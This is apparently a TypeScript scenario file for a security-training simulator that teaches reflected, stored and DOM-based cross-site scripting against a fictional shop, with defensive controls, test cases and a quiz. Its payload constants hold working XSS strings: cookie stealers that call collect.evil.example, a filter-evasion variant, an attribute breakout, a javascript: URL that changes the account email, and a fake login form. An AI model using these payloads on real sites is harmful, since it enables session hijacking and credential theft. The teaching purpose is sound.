import type { Adjustment, ScenarioModule } from "@/lib/sim/types";
import { runXss, type XssData } from "./sim";
import { XssInspector } from "./Inspector";

const P_SCRIPT = "<script>new Image().src='//collect.evil.example/c?'+document.cookie</script>";
const P_IMG = `<img src=x onerror="new Image().src='//collect.evil.example/c?'+document.cookie">`;
const P_ATTR = `" onmouseover="new Image().src='//collect.evil.example/c?'+document.cookie`;
const P_JSURL = "javascript:fetch('/api/account/email',{method:'POST',body:'attacker@evil.example'})";
const P_NESTED = "<scr<script>ipt>new Image().src='//collect.evil.example/c?'+document.cookie</scr</script>ipt>";
const P_FORM = `<h3>Session expired</h3><form action="https://collect.evil.example/login"><input name="pw" type="password" placeholder="Password"><button>Sign in</button></form>`;
const LEGIT = `Love this kettle <3 — "fast" shipping & a great price!`;

export const xss: ScenarioModule<XssData> = {
  meta: {
    id: "xss",
    code: "B",
    title: "Cross-Site Scripting",
    tagline: "When a comment becomes code in someone else's browser.",
    category: "Web application",
    level: "Intermediate",
    minutes: 20,
    summary:
      "Northwind's shop echoes search terms, stores product comments and renders the URL fragment with JavaScript. Inject script through all three, steal a session, and learn why encoding for the context, safe DOM APIs and CSP beat blacklists.",
    objectives: [
      "Distinguish reflected, stored and DOM-based XSS",
      "Explain why injection depends on the output context (body, attribute, URL)",
      "Fix the root cause with context-aware output encoding and safe DOM APIs",
      "Use CSP and HttpOnly as defense in depth — and know their limits",
    ],
    standards: ["OWASP A05:2025 Injection", "CWE-79", "CWE-1004", "W3C CSP Level 3"],
    badge: { id: "xss-hunter", name: "XSS Hunter" },
    skills: { web: 3 },
  },
  topology: {
    nodes: [
      { id: "attacker", kind: "attacker", label: "Attacker", position: [-8.6, 0, -3.2], props: { Goal: "Run script in a customer's session", Delivery: "Comments, crafted links" } },
      { id: "collect", kind: "server", label: "collect.evil.example", position: [-3.4, 0, -4.6], props: { Role: "Attacker's collection endpoint", Logs: "Every request's query string" } },
      { id: "victim", kind: "client", label: "Victim browser", position: [-7.2, 0, 3.4], props: { User: "Dana (signed in)", Cookie: "sid=7f3c9a1e4b2d", Browser: "Evergreen browser" } },
      { id: "app", kind: "server", label: "app.northwind.test", position: [1.6, 0, 0.8], props: { Pages: "/search, /products/42", Templating: "Server-side templates + app.js", Session: "Cookie sid" } },
      { id: "db", kind: "database", label: "Comments DB", position: [6.6, 0, -2.2], props: { Table: "comments(name, website, text)", Stores: "Exactly what it is given" } },
    ],
    links: [
      { from: "attacker", to: "app" },
      { from: "attacker", to: "victim", dashed: true },
      { from: "victim", to: "app" },
      { from: "app", to: "db" },
      { from: "victim", to: "collect", dashed: true },
    ],
    zones: [
      { id: "internet", label: "Public Internet", center: [-6, -0.4], size: [8.8, 11], tone: "untrusted" },
      { id: "northwind", label: "Northwind (app.northwind.test)", center: [4.2, -0.6], size: [8.4, 8.4], tone: "trusted" },
    ],
    camera: { position: [-1, 11, 14], target: [-0.6, 0, 0], fov: 42 },
  },
  controls: [
    {
      kind: "select",
      key: "xssType",
      label: "XSS type",
      description: "How the payload reaches the victim's page.",
      group: "attack",
      options: [
        { value: "stored", label: "Stored", description: "Saved as a product comment, served to every visitor" },
        { value: "reflected", label: "Reflected", description: "Echoed from the query string of a crafted link" },
        { value: "dom", label: "DOM-based", description: "Client-side JS writes location.hash into the page" },
      ],
    },
    {
      kind: "select",
      key: "context",
      label: "Injection context",
      description: "Where in the HTML the value ends up.",
      group: "attack",
      options: [
        { value: "html", label: "HTML body", description: "<p>{value}</p>" },
        { value: "attr", label: "Attribute value", description: '<input value="{value}">' },
        { value: "url", label: "Link URL", description: '<a href="{value}">' },
      ],
    },
    { kind: "text", key: "payload", label: "Input value", description: "Exactly what the attacker (or customer) supplies.", group: "attack", maxLength: 200, placeholder: "<img src=x onerror=…>" },
    {
      kind: "select",
      key: "inputFilter",
      label: "Input filter",
      description: "What the server does to input before using it.",
      group: "defense",
      options: [
        { value: "none", label: "None" },
        { value: "strip", label: "Strip <script> tags (blacklist)", description: "input.replace(/<\\/?script\\b[^>]*>/gi, \"\")" },
        { value: "reject", label: "Reject any < or >", description: "400 Bad Request if /[<>]/ matches" },
      ],
    },
    { kind: "toggle", key: "encoding", label: "Context-aware output encoding", description: "Templates encode for HTML body and attributes; URLs must be http(s)/mailto.", group: "defense" },
    { kind: "toggle", key: "safeDom", label: "Safe DOM APIs", description: "Client code uses textContent / property setters instead of innerHTML.", group: "defense" },
    {
      kind: "select",
      key: "csp",
      label: "Content Security Policy",
      description: "Response header that limits which scripts may run.",
      group: "defense",
      options: [
        { value: "none", label: "None" },
        { value: "unsafe-inline", label: "script-src 'self' 'unsafe-inline'", description: "Inline scripts and handlers still allowed" },
        { value: "strict", label: "script-src 'self'", description: "No inline script, no on* handlers, no javascript:" },
      ],
    },
    { kind: "toggle", key: "httpOnly", label: "HttpOnly session cookie", description: "document.cookie cannot read the session cookie.", group: "defense" },
  ],
  attackPresets: [
    { id: "stored-script", label: "Stored <script>", description: "A comment that sends every reader's cookie away.", values: { xssType: "stored", context: "html", payload: P_SCRIPT } },
    { id: "img-onerror", label: "img onerror", description: "No <script> tag needed — an event handler fires.", values: { xssType: "stored", context: "html", payload: P_IMG } },
    { id: "nested", label: "Nested-tag evasion", description: "Survives a single-pass strip filter.", values: { xssType: "stored", context: "html", payload: P_NESTED } },
    { id: "attr-breakout", label: "Attribute breakout", description: "Reflected: a quote ends the value early.", values: { xssType: "reflected", context: "attr", payload: P_ATTR } },
    { id: "js-url", label: "javascript: URL", description: "Website field that acts as the user on click.", values: { xssType: "stored", context: "url", payload: P_JSURL } },
    { id: "dom-sink", label: "DOM innerHTML sink", description: "Payload in #fragment, never sent to the server.", values: { xssType: "dom", context: "html", payload: P_IMG } },
    { id: "fake-form", label: "Scriptless fake login", description: "Pure HTML injection — no script at all.", values: { xssType: "stored", context: "html", payload: P_FORM } },
    { id: "legit", label: "Legitimate comment", description: "A happy customer with <3 and quotes.", values: { xssType: "stored", context: "html", payload: LEGIT } },
  ],
  discoveries: [
    { key: "cookie-theft", label: "Steal a session cookie", hint: "Run script while the cookie lacks HttpOnly." },
    { key: "filter-bypass", label: "Bypass the input filter", hint: "Not all script lives in <script> tags." },
    { key: "context-breakout", label: "Break out of an attribute", hint: "A quote can end a value early." },
    { key: "dom-xss", label: "Exploit a DOM sink", hint: "The #fragment never reaches the server." },
    { key: "httponly-limit", label: "Hit the limit of HttpOnly", hint: "Hidden cookie, script still running…" },
    { key: "csp-blocked", label: "Watch CSP refuse a script", hint: "script-src without 'unsafe-inline'." },
    { key: "scriptless", label: "Inject without script", hint: "CSP governs scripts, not markup." },
    { key: "encoded", label: "Neutralize at the output", hint: "Encode for the context you write into." },
  ],
  vulnerable: { inputFilter: "none", encoding: false, safeDom: false, csp: "none", httpOnly: false },
  secure: { inputFilter: "none", encoding: true, safeDom: true, csp: "strict", httpOnly: true },
  observe: {
    intro:
      "An attacker posts a product comment on Northwind's shop. Dana, a signed-in customer, opens the same page a minute later. Follow the comment from the form to the database to Dana's browser — and watch where text turns into code.",
    attack: { xssType: "stored", context: "html", payload: P_SCRIPT },
  },
  run: runXss,
  defend: {
    brief:
      "Northwind's shop renders comments, search terms and URL fragments without encoding, and its session cookie is readable by script. A pentest suite will try six XSS techniques — and a real customer will post a comment with \"<3\" and quotes in it.",
    objective: "No attacker script may run and no attacker HTML may appear in the page, while the customer's comment still displays exactly as written.",
    start: { inputFilter: "none", encoding: false, safeDom: false, csp: "none", httpOnly: false },
    cases: [
      { id: "stored-script", label: "Stored <script>", description: "Cookie stealer in a comment", attack: { xssType: "stored", context: "html", payload: P_SCRIPT }, expect: "stop" },
      { id: "img-onerror", label: "img onerror handler", description: "<img src=x onerror=…>", attack: { xssType: "stored", context: "html", payload: P_IMG }, expect: "stop" },
      { id: "attr-breakout", label: "Reflected attribute breakout", description: '" onmouseover="…', attack: { xssType: "reflected", context: "attr", payload: P_ATTR }, expect: "stop" },
      { id: "js-url", label: "javascript: website link", description: "Changes the account email on click", attack: { xssType: "stored", context: "url", payload: P_JSURL }, expect: "stop" },
      { id: "dom-sink", label: "DOM-based via #fragment", description: "innerHTML sink, img onerror", attack: { xssType: "dom", context: "html", payload: P_IMG }, expect: "stop" },
      { id: "fake-form", label: "Scriptless fake login form", description: "HTML injection, no script", attack: { xssType: "stored", context: "html", payload: P_FORM }, expect: "stop" },
      { id: "legit", label: "Customer comment", description: `"${LEGIT}" must display as written`, attack: { xssType: "stored", context: "html", payload: LEGIT }, expect: "serve" },
    ],
    assess: (c) => {
      const out: Adjustment[] = [];
      if (c.encoding) out.push({ label: "Root cause fixed on the server", delta: 0, detail: "Context-aware encoding turns every reflected or stored value into text, whatever it contains." });
      if (c.safeDom) out.push({ label: "DOM sink fixed", delta: 0, detail: "textContent and property setters never invoke the HTML parser, so the fragment can't become markup." });
      else out.push({ label: "innerHTML sink still in place", delta: -10, detail: "The client-side code still hands location.hash to the HTML parser. Today CSP or luck hides it; a scriptless payload or a CSP change would expose it." });
      if (c.csp === "strict") out.push({ label: "CSP as a safety net", delta: 0, detail: "If an encoding bug slips in later, inline script, on* handlers and javascript: URLs are still refused." });
      else if (c.csp === "unsafe-inline") out.push({ label: "CSP allows 'unsafe-inline'", delta: -10, detail: "'unsafe-inline' re-allows inline script and event handlers — exactly what XSS payloads use. The policy adds almost no protection." });
      else out.push({ label: "No Content Security Policy", delta: -10, detail: "Defense in depth: without CSP, any future injection bug runs script immediately." });
      if (!c.httpOnly) out.push({ label: "Session cookie readable by script", delta: -10, detail: "Set HttpOnly so a successful injection can't simply copy the session. It won't stop script acting in the page, but it removes the easiest win." });
      if (c.inputFilter === "strip") out.push({ label: "Blacklist filter kept", delta: -5, detail: "Stripping <script> gives false confidence: handlers, javascript: URLs and nested tags pass through, and it silently rewrites user content." });
      if (c.inputFilter === "reject") out.push({ label: "Over-broad input rejection", delta: -5, detail: "Rejecting < and > blocks real customers (\"<3\", \"a < b\") and still misses payloads that need no angle brackets." });
      return out;
    },
  },
  quiz: [
    {
      id: "q1",
      prompt: "The server strips <script> tags from comments. Why does  <img src=x onerror=…>  still run?",
      options: [
        "Images are allowed to run JavaScript by design",
        "Event-handler attributes execute script too — the filter only matches one pattern",
        "The filter only runs on GET requests",
        "onerror bypasses the same-origin policy",
      ],
      answer: 1,
      explanation: "Script can enter a page through on* attributes, javascript: URLs, SVG and more. Blacklists chase payloads; encoding the output removes the whole class.",
    },
    {
      id: "q2",
      prompt: "The payload sits after the # in the URL and is written with innerHTML. Why doesn't server-side output encoding help?",
      options: [
        "Encoding only works for POST requests",
        "The fragment is never sent to the server; the dangerous write happens in client-side JavaScript",
        "Browsers decode HTML entities in fragments",
        "innerHTML ignores encoded characters",
      ],
      answer: 1,
      explanation: "Browsers keep the fragment local. The fix is in the client code: use textContent or property setters instead of HTML sinks.",
    },
    {
      id: "q3",
      prompt: "The session cookie is HttpOnly. What can an injected script still do?",
      options: [
        "Nothing — HttpOnly disables JavaScript on the page",
        "Read the cookie through document.cookie",
        "Send same-origin requests as the user — the browser attaches the cookie automatically",
        "Only show alert boxes",
      ],
      answer: 2,
      explanation: "HttpOnly hides the cookie from script, so it can't be copied. But the script runs inside the user's page and can act as them.",
    },
    {
      id: "q4",
      prompt: "With  Content-Security-Policy: script-src 'self'  and no output encoding, what can an attacker still inject?",
      options: [
        "Inline <script> blocks",
        "onerror handlers",
        "A fake login form or defacing HTML",
        "javascript: links that run on click",
      ],
      answer: 2,
      explanation: "This CSP blocks inline script, handlers and javascript: URLs — but it governs scripts, not markup. HTML injection still works until the output is encoded.",
    },
    {
      id: "q5",
      prompt: 'A template HTML-encodes a commenter\'s website into  <a href="…">. Why is that not enough?',
      options: [
        "HTML encoding corrupts URLs",
        "javascript: URLs contain no special HTML characters, so the scheme must be validated too",
        "Links can't be encoded",
        "Browsers ignore encoding inside href",
      ],
      answer: 1,
      explanation: "Context-aware output for URLs means allowing only safe schemes (http, https, mailto) and then attribute-encoding. Entity encoding alone leaves javascript: intact.",
    },
  ],
  Inspector: XssInspector,
};
